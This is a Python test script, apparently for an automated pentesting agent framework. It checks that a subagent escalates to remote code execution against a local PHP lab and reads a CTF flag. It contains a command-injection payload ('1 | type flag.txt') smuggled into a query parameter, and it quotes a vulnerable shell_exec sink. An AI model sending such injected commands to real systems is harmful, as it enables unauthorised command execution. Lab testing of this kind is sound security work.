# -*- coding: utf-8 -*-
"""端到端验证独立 RCE 升级链（本机 PHP 靶场 ``_labs/rce_cmdi_28970``）。

链路：其它漏洞的 confirmed 线索 → handoffs.escalate(to="rce") →
dispatch.run_round 识别 rce GoalSpec → RceAgent 读取 handoff → 经 gateway 调用
真实 confirm_cmdi（HttpClient 请求靶场）→ confirmed → handoff 标记 consumed →
再用命令注入读取 flag 证明命令执行闭环。

用法：先启动靶场 ``php -S 127.0.0.1:28970 router.php``（在 _labs/rce_cmdi_28970 下），
然后 ``python scripts/verify_rce_chain.py``。
"""
from __future__ import annotations

import asyncio
import sys
from pathlib import Path
from types import SimpleNamespace

ROOT = Path(__file__).resolve().parent.parent
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

BASE = "http://127.0.0.1:28970"
FLAG = "NSSCTF{rce-independent-ok}"


async def main() -> int:
    from deepagent import confirm
    from deepagent.context import PlannerContext
    from deepagent.mcp.executors.http_client import HttpClient
    from deepagent.mcp.executors.meta_executor import MetaToolExecutor
    from deepagent.subagents import dispatch, handoffs, specs

    client = HttpClient({})
    loop = asyncio.get_running_loop()

    async def confirm_cmdi_tool(url="", param="", value="1", method="GET",
                                session="", timeout=15):
        return await loop.run_in_executor(
            None,
            lambda: confirm.confirm_cmdi(client, str(url or ""), str(param or ""),
                                         method=str(method or "GET"),
                                         session=str(session or ""),
                                         timeout=float(timeout or 15)),
        )

    pl = PlannerContext()
    pl.surface = {"target": BASE + "/"}
    pl.auth_session = ""
    # 模拟“其它漏洞（如源码审计的 command_exec sink / SSTI confirmed）升级到 rce”
    h = handoffs.escalate(
        pl, from_agent="code_audit", vuln_class="cmdi",
        url=BASE + "/api/ping", param="host", method="GET",
        target=BASE + "/", sink="command_exec",
        evidence="shell_exec(\"ping -n 1 \" . $_GET['host'])",
    )
    spec = specs.create(pl, "rce", "对已升级的命令入口确认并利用",
                        success="confirm_cmdi confirmed 且 flag 被读出", round_no=1)
    pl.agent_spawn_queue.append({
        "agent": "rce", "goal": spec["goal"], "round": 1,
        "spec_id": spec["id"], "skills": [],
    })
    state = SimpleNamespace(
        session_id="rce-e2e", current_goal=f"对 {BASE}/ 做渗透测试，读出 flag",
        planner=pl, current_tasks=[], execution_round=1,
    )
    ex = MetaToolExecutor({"confirm_cmdi": confirm_cmdi_tool})
    out = await dispatch.run_round(ex, state, steps=2, budget=2, llm=None)
    rows = [r for r in out if r.get("subagent") == "rce"]
    sess = pl.agent_sessions.get("rce") or {}
    print("spec:", spec["id"], spec["status"], "handoff:", h["id"], h["status"])
    print("session:", sess.get("status"), sess.get("stop_reason"),
          "steps", sess.get("steps"), "rows", len(rows))
    for r in rows:
        output = (r.get("output") or {}) if isinstance(r, dict) else {}
        print("row:", r.get("tool"), "ok=", r.get("success"),
              "verdict=", output.get("verdict"), "evidence=",
              str(output.get("evidence") or "")[:130])

    ok = (
        bool(rows)
        and any(str((r.get("output") or {}).get("verdict") or "") == "confirmed"
                for r in rows if isinstance(r, dict))
        and str(spec.get("status")) == "done"
        and str(h.get("status")) == "consumed"
    )
    # 用同一命令注入点读出 flag，证明命令执行闭环（不是只看 marker）
    resp = await loop.run_in_executor(
        None, lambda: client.request("GET", BASE + "/api/ping",
                                     params={"host": "1 | type flag.txt"}),
    )
    text = str(resp.get("text") or "")
    hit = FLAG in text
    print("flag_read:", hit, repr(text[:140]))
    ok = ok and hit
    print("PASS" if ok else "FAIL: RCE 独立升级链未闭环")
    return 0 if ok else 1


if __name__ == "__main__":
    raise SystemExit(asyncio.run(main()))
